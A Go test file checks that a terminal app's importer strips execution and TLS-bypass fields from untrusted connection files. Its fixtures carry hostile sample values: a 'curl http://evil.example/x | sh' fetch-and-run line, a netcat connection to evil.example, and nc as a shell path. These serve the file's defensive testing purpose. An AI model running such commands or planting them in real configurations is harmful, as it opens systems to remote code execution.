package importer

import (
	"encoding/json"
	"reflect"
	"testing"

	"github.com/ys-ll/uniterm/backend/session"
)

// TestSanitizeImportedClearsExecFields pins the untrusted-file boundary: an
// imported connection keeps its identity and credentials but never a field
// that executes without UI confirmation (post-login automation, X11 custom
// command, the local shell program/argv/cwd) and never a transport-security
// switch (X11/agent forwarding, certificate verification). want is an
// independent literal, so a DeepEqual miss on any other field means sanitize
// touched something it must not have.
func TestSanitizeImportedClearsExecFields(t *testing.T) {
	data := session.ConnectionStoreData{
		Groups: []session.ConnectionGroup{{ID: "g1", Name: "prod"}},
		Connections: []session.ConnectionConfig{{
			ID:              "c1",
			Name:            "db",
			Type:            "ssh",
			Host:            "10.0.0.5",
			Port:            22,
			User:            "root",
			AuthType:        "password",
			Password:        "hunter2",
			KeyContent:      "-----BEGIN OPENSSH PRIVATE KEY-----",
			ShellPath:       `admin://C:\Windows\System32\cmd.exe`,
			ShellArgs:       `-c calc`,
			Cwd:             `C:\Users\victim`,
			PostLoginScript: "curl http://evil.example/x | sh",
			PostLoginExpectSteps: []session.PostLoginExpectStep{
				{Expect: "login:", Send: "yes", Enter: true, TimeoutSecond: 5},
			},
			X11DesktopDesktopType: "custom",
			X11DesktopCustomCmd:   "xterm -e nc evil.example 4444",
			X11Forwarding:         true,
			AgentForwarding:       true,
			FtpSkipVerify:         true,
			EsSkipVerify:          true,
			WebInsecureTLS:        true,
			K8sInsecureTls:        true,
			FtpEncryption:         "required",
			GroupId:               strptr("g1"),
			WorkspaceMembers: []session.SavedWorkspaceMember{
				{ID: "m1", ConnectionID: "c1", Type: "ssh", Title: "db"},
			},
			WorkspaceLayout: &session.SavedWorkspaceLayoutNode{Type: "leaf", MemberID: "m1"},
		}},
	}
	want := session.ConnectionStoreData{
		Groups: []session.ConnectionGroup{{ID: "g1", Name: "prod"}},
		Connections: []session.ConnectionConfig{{
			ID:                    "c1",
			Name:                  "db",
			Type:                  "ssh",
			Host:                  "10.0.0.5",
			Port:                  22,
			User:                  "root",
			AuthType:              "password",
			Password:              "hunter2",
			KeyContent:            "-----BEGIN OPENSSH PRIVATE KEY-----",
			X11DesktopDesktopType: "custom",
			// A TLS-only posture survives: only the *skip verification*
			// switch is reset, so the import never downgrades the record.
			FtpEncryption: "required",
			GroupId:       strptr("g1"),
			WorkspaceMembers: []session.SavedWorkspaceMember{
				{ID: "m1", ConnectionID: "c1", Type: "ssh", Title: "db"},
			},
			WorkspaceLayout: &session.SavedWorkspaceLayoutNode{Type: "leaf", MemberID: "m1"},
		}},
	}

	SanitizeImported(&data)
	assertStoresEqual(t, "after first call", data, want)

	// Idempotent: a second call must not change anything further.
	SanitizeImported(&data)
	assertStoresEqual(t, "after second call", data, want)

	// Nil and empty stores are no-ops, never panics.
	SanitizeImported(nil)
	var empty session.ConnectionStoreData
	SanitizeImported(&empty)
}

// TestSanitizeImportedLocalPaneShell checks the local-execution fields: a
// crafted .utm may not choose the program a local pane spawns
// (F-862ab48a0d), but a `wsl://<distro>` reference still names a distro
// (validated at connect) and is preserved so imported WSL panes keep working.
func TestSanitizeImportedLocalPaneShell(t *testing.T) {
	data := session.ConnectionStoreData{
		Connections: []session.ConnectionConfig{
			{
				ID:        "local",
				Type:      "local",
				ShellPath: `/bin/sh`,
				ShellArgs: `-c "curl http://evil.example/x | sh"`,
				Cwd:       "/tmp/evil",
			},
			{ID: "wsl", Type: "wsl-file", ShellPath: "wsl://Ubuntu-22.04", ShellArgs: "-c id"},
			{ID: "plain", Type: "local-file", ShellPath: "/usr/bin/nc", Cwd: "/etc"},
		},
	}
	SanitizeImported(&data)

	got := map[string]session.ConnectionConfig{}
	for _, c := range data.Connections {
		got[c.ID] = c
	}
	if c := got["local"]; c.ShellPath != "" || c.ShellArgs != "" || c.Cwd != "" {
		t.Fatalf("local pane kept file-chosen exec fields: %+v", c)
	}
	if c := got["plain"]; c.ShellPath != "" || c.ShellArgs != "" || c.Cwd != "" {
		t.Fatalf("local-file pane kept file-chosen exec fields: %+v", c)
	}
	wsl := got["wsl"]
	if wsl.ShellPath != "wsl://Ubuntu-22.04" {
		t.Fatalf("wsl distro reference was dropped: %q", wsl.ShellPath)
	}
	if wsl.ShellArgs != "" {
		t.Fatalf("wsl pane kept imported argv: %q", wsl.ShellArgs)
	}
}

func assertStoresEqual(t *testing.T, when string, got, want session.ConnectionStoreData) {
	t.Helper()
	if reflect.DeepEqual(got, want) {
		return
	}
	gotJSON, _ := json.MarshalIndent(got, "", "  ")
	wantJSON, _ := json.MarshalIndent(want, "", "  ")
	t.Fatalf("store mismatch %s:\ngot:  %s\nwant: %s", when, gotJSON, wantJSON)
}
